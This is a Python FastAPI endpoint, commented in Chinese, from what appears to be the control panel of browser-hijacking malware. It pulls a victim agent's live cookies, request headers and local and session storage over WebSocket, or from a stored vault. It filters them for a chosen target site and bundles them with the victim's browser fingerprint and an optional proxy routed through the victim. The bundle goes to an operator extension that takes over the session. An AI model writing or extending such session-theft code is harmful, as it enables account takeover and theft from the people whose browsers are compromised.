"""Admin：权限接管会话包（replay-context，供操作员扩展注入 Cookie）"""
from urllib.parse import urlparse

from fastapi import APIRouter, Depends, HTTPException, Request

from core.config import settings
from core.database import db
from deps.auth import require_console_user
from models.schemas import ReplayContextRequest
from services.audit_log import audit_operation
from services.cookie_replay import (
    latest_cookies_from_vault,
    latest_request_headers_from_vault,
    latest_storage_from_vault,
    normalize_target_url,
    select_cookies_for_target,
)
from services.ws_hub import hub

router = APIRouter()


def _sanitize_replay_headers(headers: dict | None) -> dict:
    """过滤不应复用的头，避免 Cookie/来源头污染会话。"""
    if not isinstance(headers, dict):
        return {}
    blocked_exact = {
        "host",
        "connection",
        "content-length",
        "cookie",
        "origin",
        "referer",
        "proxy-authorization",
        "proxy-authenticate",
        "transfer-encoding",
    }
    out: dict[str, str] = {}
    for k, v in headers.items():
        ks = str(k or "").strip()
        if not ks:
            continue
        lk = ks.lower()
        if lk in blocked_exact:
            continue
        if lk.startswith("sec-fetch") or lk.startswith("sec-ch-ua"):
            continue
        vv = str(v or "").replace("\r", " ").replace("\n", " ").strip()
        if not vv:
            continue
        out[ks] = vv
    return out


@router.post("/agents/{agent_id}/replay-context")
async def post_replay_context(
    agent_id: str,
    body: ReplayContextRequest,
    request: Request,
    username: str = Depends(require_console_user),
):
    """
    为「操作员扩展 + 控制端浏览器」准备会话包：优先经 WebSocket 向在线 Agent 拉取最新 Cookie 与请求头，
    失败则使用 Vault 中最近一次回传；可按目标 URL 过滤域；可选附带绑定代理节点信息。
    """
    try:
        agents_collection = db.get_collection("agents")
        agent_doc = await agents_collection.find_one({"agent_id": agent_id})
        if not agent_doc:
            raise HTTPException(status_code=404, detail="Agent 不存在")

        target = normalize_target_url(body.target_url)
        if not target or "://" not in target:
            raise HTTPException(status_code=400, detail="target_url 无效")
        if not urlparse(target).hostname:
            raise HTTPException(status_code=400, detail="target_url 缺少有效主机名")

        live = await hub.request_cookies_from_agent(agent_id, timeout=28.0)
        live_headers = await hub.request_headers_from_agent(
            agent_id, target_url=target, timeout=28.0
        )
        cookies_raw: list = []
        request_headers: dict = {}
        source = "none"
        headers_source = "none"

        if (
            isinstance(live, dict)
            and live.get("success")
            and isinstance(live.get("cookies"), list)
            and len(live["cookies"]) > 0
        ):
            cookies_raw = live["cookies"]
            source = "live"

        if not cookies_raw:
            vault_coll = db.get_collection("vault")
            vault_cookies = await latest_cookies_from_vault(vault_coll, agent_id)
            if vault_cookies:
                cookies_raw = vault_cookies
                source = "vault"
            vault_headers = await latest_request_headers_from_vault(vault_coll, agent_id)
            if vault_headers:
                request_headers = _sanitize_replay_headers(vault_headers)
                headers_source = "vault"

        if (
            isinstance(live_headers, dict)
            and live_headers.get("success")
            and isinstance(live_headers.get("request_headers"), dict)
            and len(live_headers["request_headers"]) > 0
        ):
            request_headers = _sanitize_replay_headers(live_headers["request_headers"])
            headers_source = "live"

        storage_snapshot: dict[str, object] = {}
        storage_source = "none"
        try:
            latest = live_headers.get("latest") if isinstance(live_headers, dict) else None
            tab_id_raw = latest.get("tab_id") if isinstance(latest, dict) else None
            tab_id = int(tab_id_raw) if tab_id_raw is not None else None
            if tab_id is not None and tab_id >= 0:
                live_storage = await hub.request_storage_from_agent(
                    agent_id,
                    tab_id=tab_id,
                    storage_type="both",
                    timeout=18.0,
                )
                if live_storage.get("success"):
                    st = live_storage.get("storage") or {}
                    if isinstance(st, dict):
                        ls = st.get("localStorage")
                        ss = st.get("sessionStorage")
                        if isinstance(ls, dict) or isinstance(ss, dict):
                            storage_snapshot = {
                                "localStorage": dict(ls or {}),
                                "sessionStorage": dict(ss or {}),
                            }
                            storage_source = "live"
        except Exception:
            storage_snapshot = {}
            storage_source = "none"

        if not storage_snapshot:
            vault_coll = db.get_collection("vault")
            storage_from_vault = await latest_storage_from_vault(vault_coll, agent_id)
            if storage_from_vault:
                storage_snapshot = storage_from_vault
                storage_source = "vault"

        if not cookies_raw:
            err = isinstance(live, dict) and live.get("error")
            msg = "无法获取 Cookie"
            if err == "agent_ws_offline":
                msg += "（Agent WebSocket 离线且无 Vault 缓存）"
            elif err == "cookies_timeout":
                msg += "（等待 Agent 响应超时且无 Vault 缓存）"
            raise HTTPException(status_code=400, detail=msg)

        selected, warns = select_cookies_for_target(cookies_raw, target)
        if not selected:
            raise HTTPException(status_code=400, detail="过滤后 Cookie 为空")
        if not request_headers:
            warns.append("未获取到可复用请求头，将仅复用 Cookie 与 Agent 指纹头")

        proxy_out = None
        if body.proxy_node_id:
            coll = db.get_collection("proxy_nodes")
            node = await coll.find_one(
                {"node_id": body.proxy_node_id, "agent_id": agent_id}
            )
            if not node:
                raise HTTPException(
                    status_code=404, detail="代理节点不存在或不属于该 Agent"
                )
            if not node.get("enabled", True):
                raise HTTPException(status_code=400, detail="代理节点已禁用")
            listen = (node.get("listen_host") or "0.0.0.0").strip()
            if body.proxy_connect_host and body.proxy_connect_host.strip():
                phost = body.proxy_connect_host.strip()
            elif listen and listen not in ("0.0.0.0", "::"):
                phost = listen
            else:
                phost = settings.OPERATOR_PROXY_HOST
            proxy_out = {
                "host": phost,
                "port": int(node["port"]),
                "scheme": "http",
                "auth_user": node.get("auth_user"),
                "auth_password": node.get("auth_password"),
                "node_id": node.get("node_id"),
            }
            warns.append(
                "将临时把 Chrome 设为固定 HTTP 代理（影响整个配置文件），"
                "操作员扩展约 90 秒后尝试恢复先前代理设置"
            )

        agent_profile = {
            "user_agent": agent_doc.get("user_agent") or "",
            "language": agent_doc.get("language") or "",
            "platform": agent_doc.get("platform") or "",
            "timezone": agent_doc.get("timezone") or "",
            "screen_resolution": agent_doc.get("screen_resolution") or "",
            "browser": agent_doc.get("browser") or "",
            "os": agent_doc.get("os") or "",
        }

        await audit_operation(
            username=username,
            request=request,
            action="权限接管",
            summary=(
                f"{username} 为 Agent {agent_id} 构建权限接管会话包，目标 {target}，"
                f"Cookie 来源 {source}，选用 {len(selected)} 条"
            ),
            detail={
                "agent_id": agent_id,
                "target_url": target,
                "cookies_source": source,
                "cookies_selected_count": len(selected),
                "cookies_total_before_filter": len(cookies_raw),
                "request_headers_source": headers_source,
                "request_headers_count": len(request_headers),
                "storage_source": storage_source,
                "storage_local_count": len(storage_snapshot.get("localStorage") or {}),
                "storage_session_count": len(storage_snapshot.get("sessionStorage") or {}),
                "proxy_node_id": body.proxy_node_id,
                "warnings_count": len(warns),
            },
        )

        return {
            "ok": True,
            "target_url": target,
            "cookies": selected,
            "cookies_source": source,
            "cookies_total_before_filter": len(cookies_raw),
            "request_headers": request_headers,
            "request_headers_source": headers_source,
            "proxy": proxy_out,
            "agent_profile": agent_profile,
            "storage_snapshot": storage_snapshot,
            "storage_source": storage_source,
            "warnings": warns,
        }
    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(
            status_code=500, detail=f"构建会话包失败: {str(e)}"
        )
